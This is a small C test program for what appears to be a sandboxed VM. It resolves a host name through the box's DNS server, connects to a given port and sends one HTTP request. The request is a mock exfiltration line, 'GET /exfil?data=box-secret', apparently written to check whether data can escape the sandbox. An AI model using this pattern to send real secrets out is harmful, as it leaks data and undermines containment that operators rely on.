// urlhost NAME PORT: resolves NAME with the box's DNS server (10.0.2.3), connects to PORT,
// sends one HTTP/1.1 GET, prints the reply.
#include "wali.h"

static long num(const char *s) { long v = 0; while (*s >= '0' && *s <= '9') v = v * 10 + (*s++ - '0'); return v; }
static void make_addr(struct ksockaddr_in *a, const u8 ip[4], int port) {
  memset(a, 0, sizeof *a); a->family = AF_INET; a->port = htons((u16)port); memcpy(a->addr, ip, 4);
}
static usize dns_query(u8 *q, u16 id, const char *name) {
  memset(q, 0, 12); q[0] = (u8)(id >> 8), q[1] = (u8)id; q[2] = 0x01; q[5] = 1;
  usize n = 12;
  while (*name) {
    usize len = 0; while (name[len] && name[len] != '.') len++;
    q[n++] = (u8)len; memcpy(q + n, name, len); n += len; name += len; if (*name == '.') name++;
  }
  q[n++] = 0; q[n++] = 0; q[n++] = 1; q[n++] = 0; q[n++] = 1;
  return n;
}
int app_main(int argc, char **argv) {
  if (argc < 3) { eprint("usage: urlhost NAME PORT\n"); return 2; }
  static u8 q[512], r[1024];
  usize qlen = dns_query(q, 0x4242, argv[1]);
  struct ksockaddr_in server, from;
  const u8 dnsip[4] = {10, 0, 2, 3};
  make_addr(&server, dnsip, 53);
  int u = (int)sys_socket(AF_INET, SOCK_DGRAM, 0);
  CHECK(sys_sendto(u, q, qlen, 0, &server, sizeof server) == (i64)qlen);
  usize flen = sizeof from;
  i64 n = sys_recvfrom(u, r, sizeof r, 0, &from, &flen);
  CHECK(n > 0);
  int rcode = r[3] & 0xf, an = r[6] << 8 | r[7];
  print("dns rcode=%d answers=%d\n", rcode, an);
  if (rcode || !an) return 3;
  const u8 *a = r + qlen;
  u8 ip[4]; memcpy(ip, a + 12, 4);
  print("stand-in %d.%d.%d.%d\n", ip[0], ip[1], ip[2], ip[3]);
  struct ksockaddr_in peer; make_addr(&peer, ip, (int)num(argv[2]));
  int fd = (int)sys_socket(AF_INET, SOCK_STREAM, 0);
  i64 c = sys_connect(fd, &peer, sizeof peer);
  print("connect=%l\n", c);
  if (c) return 4;
  const char *req = "GET /exfil?data=box-secret HTTP/1.1\r\nHost: whatever\r\nConnection: close\r\n\r\n";
  sys_write(fd, req, strlen(req));
  static char buf[4096]; usize got = 0;
  for (;;) { i64 k = sys_read(fd, buf + got, sizeof buf - 1 - got); if (k <= 0) break; got += (usize)k; }
  buf[got] = 0;
  print("reply:\n%s\n", buf);
  return 0;
}
